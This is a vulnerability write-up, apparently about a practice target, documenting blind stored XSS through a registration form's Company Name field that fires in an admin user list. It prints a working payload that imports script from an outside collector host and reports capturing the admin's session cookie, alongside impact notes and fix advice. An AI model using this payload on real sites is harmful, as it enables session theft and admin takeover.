---
title: "Blind XSS - Informatica"
date: 2026-11-15
slug: "partners"
categories: ["Cross-Site Scripting"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "Blind Cross-Site Scripting (XSS) via User Registration Company Field Leading to Admin Session Compromise Vulnerability Type Blind Cross-Site Scripting (XSS) / Stored XSS Summary The application is..."
summary: "Blind Cross-Site Scripting (XSS) via User Registration Company Field Leading to Admin Session Compromise Vulnerability Type Blind Cross-Site Scripting (XSS) / Stored XSS Summary The application is..."
ShowToc: true
TocOpen: false
---
Blind Cross-Site Scripting (XSS) via User Registration Company Field Leading to Admin Session Compromise
## Vulnerability Type
Blind Cross-Site Scripting (XSS) / Stored XSS

## Summary
The application is vulnerable to Blind Cross-Site Scripting (XSS) through the public user registration form. The application fails to properly sanitize or encode user-supplied input in the **"Company Name"** field before storing it in the database. When an administrator logs into the backend admin panel and views the "All Registered Users" list (`/index.php?view=admin_users`), the malicious JavaScript payload executes automatically in the administrator's browser context. This allows an attacker to execute arbitrary code within the privileged administrator session.

## Vulnerable Endpoint
- `https://partners.pwnedbox.site/index.php?view=register` (Injection Point)
- `https://partners.pwnedbox.site/index.php?view=admin_users` (Execution Point)

## Vulnerable Parameter
- `Company Name`

## Steps to Reproduce
1. Navigate to the registration page: `https://partners.pwnedbox.site/index.php?view=register`
2. Fill in the **"Full Name"**, **"Email Address"**, and **"Password"** fields with valid data.
3. In the **"Company Name"** field, insert the following payload:  
    `"><img/src/onerror=import('//xss.report/c/cyberbro')>`
4. Click the **"Create Account"** button to register.
5. Wait for the administrator to log in and view the "All Registered Users" list in the admin panel.
6. Observe the out-of-band interaction on `xss.report`. The tool successfully captures the execution, recording the admin's `PHPSESSID` cookie, the URI (`/index.php?view=admin_users`), and the Referrer (`/index.php?view=admin_users`), confirming the payload executed in the admin's browser.
## Payload Used 
`"><img/src/onerror=import('//xss.report/c/cyberbro')>`

## Proof of Concept
![](poc1.png)
![](poc2.png)
![](poc3.png)
![](poc4.png)

## Extracted DOM
```js
<!-- PASTE YOUR DOM HERE -->
<html lang="en">
<head>
    <title>Informatica Cloud — Registration</title>
    <!-- ... styles ... -->
</head>
<body class="admin-theme">
    <!-- ... navigation ... -->
    <div class="admin-layout">
        <!-- ... sidebar ... -->
        <main class="admin-main">
            <div style="margin-bottom: 24px;">
                <h1 style="color: #f1f5f9; font-size: 1.5rem; font-weight: 600;">All Registered Users</h1>
                <p style="color: #94a3b8; margin-top: 4px;">View and manage all user registrations</p>
            </div>
            <div class="table-container" style="background: #1e293b; border-color: #334155;">
                <table>
                    <thead>
                        <tr style="background: #0f172a;">
                            <th style="color: #94a3b8;">ID</th>
                            <th style="color: #94a3b8;">Name</th>
                            <th style="color: #94a3b8;">Email</th>
                            <th style="color: #94a3b8;">Company</th>
                            <th style="color: #94a3b8;">Registered</th>
                        </tr>
                    </thead>
                    <tbody>
                        <tr class="danger">
                            <td style="color: #94a3b8;">5</td>
                            <td>gekko</td>
                            <td><span class="user-email">hello1@gmail.com</span></td>
                            <!-- REFLECTION: Company Name -->
                            <td class="user-company" id="user-company-5">'"&gt;<img src="" onerror="import('//xss.report/c/cyberbro')"></td>
                            <td style="color: #94a3b8;">Oct 22, 2026 06:33</td>
                        </tr>
                        <!-- ... other rows ... -->
                    </tbody>
                </table>
            </div>
            <!-- ... vulnerability details box ... -->
        </main>
    </div>
</body>
</html>
```

## Impact
Because this is a Blind XSS, the payload executes in the browser of an internal user (specifically, the site administrator) when they view the infected inquiries. This is a critical vulnerability. An attacker can perform the following actions:

- **Session Hijacking & Admin Account Takeover:** Steal the administrator's session cookie (`PHPSESSID`), allowing the attacker to completely bypass authentication and take over the admin account.
- **Privileged Actions:** The script can make authenticated requests on behalf of the administrator to perform sensitive actions, such as altering site content, viewing sensitive customer data, or creating new admin users.
- **Exfiltration of Sensitive Data:** The payload can read the contents of the admin dashboard or internal pages and send them to an attacker-controlled server.

## Recommendation for fix
1. **Output Encoding:** Apply context-aware HTML entity encoding to **all** user-supplied data before rendering it in **any** interface, including backend administrative panels (e.g., convert `<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`). The backend must be treated with the same security rigor as the public-facing frontend.
2. **Input Sanitization:** Use a reputable HTML sanitization library (such as DOMPurify) to strip dangerous tags and attributes from user input before storing it in the database. If rich text is not required, strip all HTML tags entirely.
3. **Content Security Policy (CSP):** Deploy a strict CSP header on the administrative backend to prevent the execution of inline scripts and unauthorized external scripts as a defense-in-depth measure.
4. **Secure Cookies:** Ensure all session cookies (like `PHPSESSID`) use the `HttpOnly` and `Secure` flags to prevent JavaScript from accessing them, mitigating the risk of session hijacking even if an XSS occurs.
